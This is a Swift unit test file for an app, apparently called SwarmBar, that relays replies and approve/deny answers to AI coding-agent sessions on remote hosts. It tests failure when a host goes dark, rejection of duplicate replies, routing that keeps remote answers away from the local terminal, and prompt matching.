        // The first read is in flight when the host goes dark.
        await untilCalls(1, on: rig)
        rig.store.noteRemoteReachability(host: "devbox", .unreachable("down"))
        #expect(await reply.value == .failed(
            "The session on devbox changed while reading its screen, so nothing was sent."))
        #expect(await rig.helper.commands == ["capture"])
    }

    @Test func aSecondSendWhileReplyingPastesNothing() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": Self.screens], delay: .milliseconds(200))
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        let first = Task { await rig.supervisor.performReply(session, text: "use main") }
        let deadline = ContinuousClock.now + .seconds(2)
        while !rig.supervisor.answering.contains(session.id) && ContinuousClock.now < deadline {
            await Task.yield()
        }
        #expect(await rig.supervisor.performReply(session, text: "use main")
            == .failed("SwarmBar is already answering this session."))
        #expect(await first.value == .sent)
        #expect(await rig.helper.commands == ["capture", "paste", "capture", "keys"])
    }

    // MARK: - The store

    @MainActor private final class RecordingActions: RemoteActing {
        var answers: [(UUID, Bool)] = []
        var replies: [(UUID, String)] = []
        var repliable = true
        func answerability(for session: AgentSession) -> RemoteAnswerability { .keystrokes }
        func canReply(_ session: AgentSession) -> Bool { repliable }
        func answer(_ session: AgentSession, allow: Bool) { answers.append((session.id, allow)) }
        func reply(
            _ session: AgentSession, text: String,
            completion: @escaping @MainActor (SessionStore.ReplyResult) -> Void
        ) {
            replies.append((session.id, text))
            completion(.sent)
        }
    }

    @Test func remoteReplyNeverUsesLocalTerminal() {
        let store = SessionStore(defaults: TestPreferences())
        var local: [AgentSession] = []
        store.localReplyObserver = { session, _ in local.append(session) }
        let actions = RecordingActions()
        store.remoteActions = actions

        let remote = waiting()
        store.upsert(remote)
        var results: [SessionStore.ReplyResult] = []
        store.sendReply(remote, text: "use main") { results.append($0) }
        #expect(local.isEmpty)
        #expect(actions.replies.map(\.0) == [remote.id])
        #expect(actions.replies.map(\.1) == ["use main"])
        #expect(results == [.sent])

        // The Reply button follows the remote side's answer, and a local
        // row always offers it.
        #expect(store.canReply(remote))
        actions.repliable = false
        #expect(!store.canReply(remote))
        store.remoteActions = nil
        #expect(!store.canReply(remote))

        // The local seam does see a local row, so the empty list above
        // means something.
        let here = AgentSession(
            tool: .kimiCode, projectName: "proj", projectPath: URL(fileURLWithPath: "/tmp"),
            status: .waitingInput(prompt: ""))
        store.upsert(here)
        #expect(store.canReply(here))
        store.sendReply(here, text: "go") { _ in }
        #expect(local.map(\.id) == [here.id])
        #expect(actions.replies.count == 1)
    }

    @Test func remoteApproveNeverUsesLocalTerminal() {
        let store = SessionStore(defaults: TestPreferences())
        store.approveSettleInterval = 0
        var routed: [AgentSession] = []
        store.localAnswerObserver = { session, _ in routed.append(session) }
        let actions = RecordingActions()
        store.remoteActions = actions

        let remote = kimi()
        store.upsert(remote)
        store.approve(remote)
        store.deny(remote)
        #expect(routed.isEmpty)
        #expect(actions.answers.map(\.0) == [remote.id, remote.id])
        #expect(actions.answers.map(\.1) == [true, false])

        // The local seam does see a local row, so the empty list above
        // means something.
        let local = AgentSession(
            tool: .kimiCode, projectName: "proj", projectPath: URL(fileURLWithPath: "/tmp"),
            status: .waitingApproval(command: "ls"))
        store.upsert(local)
        store.approve(local)
        #expect(routed.map(\.id) == [local.id])
        #expect(actions.answers.count == 2)
    }

    /// Keys confirmed for one prompt must not move a row that has since
    /// started asking about something else.
    @Test func aSentAnswerOnlyMovesTheSamePrompt() {
        let store = SessionStore(defaults: TestPreferences())
        let answered = kimi()
        store.upsert(answered)
        var newer = answered
        newer.status = .waitingApproval(command: "git push --force")
        store.upsert(newer)
        store.noteAnswer(.sent, to: answered, allow: true)
        #expect(store.sessions.first?.status == .waitingApproval(command: "git push --force"))

        store.noteAnswer(.sent, to: newer, allow: true)
        #expect(store.sessions.first?.status == .waitingApproval(
            command: .unreadable(SessionStore.keysSentReason(allow: true, tool: newer.tool))))
    }

    @Test func terminalOnlyNoteNamesTheHost() {
        #expect(RemoteRowLabel.terminalOnlyNote(host: "devbox") == "Answer in the terminal on devbox")
    }
}
